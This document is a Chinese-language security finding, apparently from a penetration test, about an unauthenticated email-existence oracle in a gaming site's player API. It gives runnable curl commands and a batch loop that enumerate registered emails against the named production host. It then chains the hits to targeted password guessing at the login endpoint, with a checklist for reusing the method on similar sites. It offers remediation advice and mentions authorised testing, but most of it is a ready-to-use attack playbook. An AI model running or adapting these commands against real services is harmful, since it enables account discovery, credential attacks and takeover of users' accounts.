# officialultrapanda 玩家 API 邮箱存在性枚举 oracle（send-verification-code 差分）

目标：`https://api.officialultrapanda.com`（玩家端 API，`/api/v1/*`，JSON 信封 `{"success":..,"message":..,"data":..}` 或 `{"success":false,"message":..,"error":..}`）

## 1. 漏洞点

`POST /api/v1/auth/send-verification-code` 是注册/找回流程的发码接口，**无需认证**，且把「邮箱是否已注册」直接编码进响应：

| 输入 | HTTP | body |
|---|---|---|
| 已注册邮箱 | **409** | `{"success":false,"message":"User already exists with this email","error":"USER_EXISTS"}` |
| 未注册邮箱 | **200** | `{"success":true,"message":"Verification code sent to your email"}` |

两分支状态码不同、error 码明确，构成稳定的存在性 oracle；实测连续调用未出现 429/封禁。

配套的 `POST /api/v1/auth/login` 请求体只有 `{email,password}`（无 captcha、无 captchaToken 字段），错误统一 `401 INVALID_CREDENTIALS`——即登录口本身不泄露账号是否存在，因此「先枚举、再定向爆破」是这条链的正确顺序。

## 2. 复现

### 2.1 前置

- 无需认证、无需注册、无需 Cookie。
- 一个候选邮箱列表（域名/姓名组合，或从客服页、隐私政策、whois、合作伙伴站点收集）。
- 限速 ≤1 req/s；对未注册邮箱这一路会真发验证码邮件，属副作用。

### 2.2 单条判定

```bash
curl -sS -o resp.json -w '%{http_code}\n' \
  -X POST 'https://api.officialultrapanda.com/api/v1/auth/send-verification-code' \
  -H 'Content-Type: application/json' \
  -d '{"email":"someone@example.com"}'
cat resp.json
```

判据：

- `409` + `USER_EXISTS` → 该邮箱**已注册**（零副作用，优先用这一路做确认）。
- `200` + `Verification code sent` → 未注册。
- `429` / `5xx` / 超时 / HTML → **无效样本**，退避重测，不要计为「未注册」。

### 2.3 批量枚举（低频单线程）

```bash
while read -r e; do
  code=$(curl -sS -o /dev/null -w '%{http_code}' -m 10 \
    -X POST 'https://api.officialultrapanda.com/api/v1/auth/send-verification-code' \
    -H 'Content-Type: application/json' -d "{\"email\":\"$e\"}")
  echo "$code $e"
  sleep 1
done < candidates.txt | tee enum_result.txt

grep '^409' enum_result.txt   # 已注册邮箱清单
```

### 2.4 接到登录口（定向弱口令）

```bash
curl -sS -X POST 'https://api.officialultrapanda.com/api/v1/auth/login' \
  -H 'Content-Type: application/json' \
  -d '{"email":"<命中的邮箱>","password":"<候选口令>"}'
# 200 {"success":true,"data":{"token":"eyJ..."}}  → 成功
# 401 {"success":false,"message":"..","error":"INVALID_CREDENTIALS"} → 失败（不区分账号不存在/口令错）
```

登录成功拿到的 JWT 可直接检查其 header/payload（本目标为 HS256，`{"id","email","role",...}`），是后续令牌类测试的样本来源。

## 3. 影响

- 任意第三方可无凭证、低成本地确认某邮箱是否为该站点注册用户；可扩展到客服/运营/管理员邮箱，为定向口令攻击、钓鱼、账号接管做准备。
- 与「登录无验证码」组合后风险从 low 上升到「可在线爆破的账号定位器」。
- 修复：对三种情况（已注册 / 未注册 / 非法）统一返回同一状态码与文案（如恒 200 `{"success":true,"message":"If the email is registered, a code has been sent"}`），并对 IP + 邮箱双维度限速与告警；登录口加入失败计数/验证码/设备指纹。

## 4. 本目标实测要点（供同类站点迁移）

- 已注册（本任务 mail.tm 自助注册账号）：409 `USER_EXISTS`。
- 未注册：200，且确实触发发信。
- `admin@officialultrapanda.com`、`support@officialultrapanda.com` 实测均 200（未注册）→ 后台账号不在主域邮箱上，直接拿 `admin@` 爆破是空转，必须回到真实注册邮箱枚举 + 业务侧邮箱候选。

## 5. 同栈站点迁移清单

1. 找 `/api/v1/auth/send-verification-code`、`/auth/register`、`/auth/forgot-password`、`/user/check-availability` 一类「预检」接口——它们是枚举 oracle 的高发点。
2. 用「一个自己已注册的邮箱 + 一个绝不存在的邮箱」做正负对照，先确认判据再做批量。
3. 同时记录登录接口的 body 字段（有无 captcha/csrfToken 字段）与错误文案是否统一，决定链路是否成立。
4. 全程只测自有/授权邮箱 + 少量字典候选，避免对第三方触发大量真实邮件。
